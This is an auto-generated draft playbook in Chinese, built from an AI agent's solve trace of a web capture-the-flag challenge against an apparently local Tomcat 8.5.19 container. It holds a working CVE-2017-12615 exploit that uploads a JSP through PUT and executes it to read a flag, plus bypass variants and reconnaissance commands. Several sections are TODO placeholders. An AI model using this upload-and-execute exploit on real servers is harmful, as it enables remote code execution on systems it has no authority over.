---
name: draft/web-acc710
description: TODO 一句话说明「web-acc710」这类题的解法骨架
when_to_use: TODO 进入信号（看到什么就该想起这条链）
categories: [web]
keywords: [TODO, TODO]
stages: [1. 侦察/指纹, 2. 影响证明/取证, 3. 侦察/指纹（复测 1）, 4. 影响证明/取证（复测 1）, 5. 侦察/指纹（复测 2）, 6. 影响证明/取证（复测 2）]
profile: pentest
source: trace-web-acc710-hy4flash-free-20261116-171039.jsonl
---

> 草稿：由 `scripts/harvest_chain.py` 从 trace 自动生成，覆盖 6 个阶段、14 个动作。
> 补完每个阶段的「判据」和「失败分支」后，把文件从 `chains/_drafts/` 移到 `chains/<方向>/`。

## 触发信号（看到这些就该想起这条链）

- 实测指纹：`默认页标题 Apache Tomcat/8.5.19`
- 侦察动作：`curl -sS -i http://host.docker.internal:8080 | head -100`

认出产品/版本（看 `Server`/`X-Powered-By` 头、默认页标题、报错页、banner）后，再按下面的阶段打。

## 关键 payload（最后一次利用，原样照抄）

```bash
set -e
B=http://host.docker.internal:8080
cat > /challenge/workspace/readflag.jsp <<'EOF'
<%@ page import="java.nio.file.*,java.lang.*" %>
<%
try { out.println("FLAG_START:"+new String(Files.readAllBytes(Paths.get("/flag.txt")),"UTF-8").trim()+":FLAG_END"); }
catch(Exception e) { out.println("ERR:"+e); }
%>
EOF
curl -sS -o /dev/null -w 'PUT -> %{http_code}\n' -X PUT --max-time 10 --data-binary @/challenge/workspace/readflag.jsp "$B/readflag.jsp/"
sleep 0.5
curl -sS --max-time 10 "$B/readflag.jsp"
```

## 判据（怎么知道打成了）

> Tomcat 8.5.19 的 CVE-2017-12615：PUT /readflag.jsp/ 返回 201，GET /readflag.jsp 由容器解析执行，页面输出 FLAG_START:flag{…}:FLAG_END，来自容器 /flag.txt

依据：`submit_flag` 的 `arguments.evidence`（模型自己写下的证据）。

## 实测记录（agent 自己的假设与死路）

- **HYPOTHESIS**：已解出：CVE-2017-12615 通过 PUT /xxx.jsp/ 写入 JSP 实现 RCE 读取 /flag.txt
- **RULED OUT**：
  - 3 步输出无新信息：use_skill({"name": "pentest/multi-flag-stage-ledger"})
  - 暂无
  - PUT 直传 .jsp 返回 404；PUT /x.jsp%20、/x.jsp::$DATA 写入但 GET 找不到文件；manager/html 403
- **EVIDENCE**：GET / 返回 Apache Tomcat/8.5.19 默认页；Server 头为空；manager/html 默认受限；GET / 返回 Apache Tomcat/8.5.19 默认页，Header 无 Server 但标题明确版本；manager/html 链接存在；PUT /readflag.jsp/ 返回 201；GET /readflag.jsp 输出 FLAG_START:flag{…}:FLAG_END；submit_flag 返回 CORRECT
- **TODO**：[x] PUT 上传最小 JSP 验证 → [x] 执行读取 /flag.txt → [x] 提交证据

## 1. 侦察/指纹

动作：
- `curl -sS -i http://host.docker.internal:8080 | head -100`

判据：上次实测最后一步返回 `HTTP/1.1 200 | Content-Type: text/html;charset=UTF-8 | Transfer-Encoding: chunked`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 2. 影响证明/取证

动作：
- `pentest/endpoint-state-proof`
- `pentest/multi-flag-stage-ledger`
- `{"query": "Apache Tomcat 8.5.19", "limit": 6}`

判据：TODO 怎么确认这一步真的成功了（能说出具体证据）

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 3. 侦察/指纹（复测 1）

动作：
- `printf '=== OPTIONS ===\n'; curl -sS -i -X OPTIONS http://host.docker.internal:8080/ | head -30; printf '\n=== manager ===\n'; curl -sS -…`
- `cat > /tmp/probe.py <<'PY'`
- `for path in 'test.jsp/' 'test.jsp%2f' 'test.jsp%20' 'test.jsp.' 'test2.jsp'; do echo "=== $path ==="; curl -sS -o /dev/null -w '%{http_co…`

判据：上次实测最后一步返回 `=== OPTIONS === | HTTP/1.1 405 | Content-Type: text/html;charset=utf-8`；下次看到同类回显再往下打。

失败分支：`for path in 'test.jsp/' 'test.jsp%2f' 'test.jsp%20' 'test.jsp.' 'test2.jsp'; do echo "=== $path ==="; curl -sS -o /dev/null -w '%{http_co…` 曾实测失败（Connection refused），先修好这条路再重试。

## 4. 影响证明/取证（复测 1）

动作：
- `cat > /tmp/shell.jsp <<'EOF'`
- `pentest/endpoint-state-proof`
- `pentest/multi-flag-stage-ledger`

判据：上次实测最后一步返回 `--- upload --- | HTTP/1.1 201 | Content-Length: 0`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 5. 侦察/指纹（复测 2）

动作：
- `curl -i -sS --max-time 15 http://host.docker.internal:8080 | head -c 6000`
- `printf '\n--- manager ---\n'; curl -sS -i --max-time 10 http://host.docker.internal:8080/manager/html | head -c 800; printf '\n--- OPTION…`
- `B=http://host.docker.internal:8080`

判据：上次实测最后一步返回 `PUT /a1.jsp -> 404 | PUT /a2.jsp/ -> 201 | PUT /a3.jsp%20 -> 201`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 6. 影响证明/取证（复测 2）

动作：
- `set -e`

判据：上次实测最后一步返回 `PUT -> 201 | FLAG_START:flag{…}:FLAG_END`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么
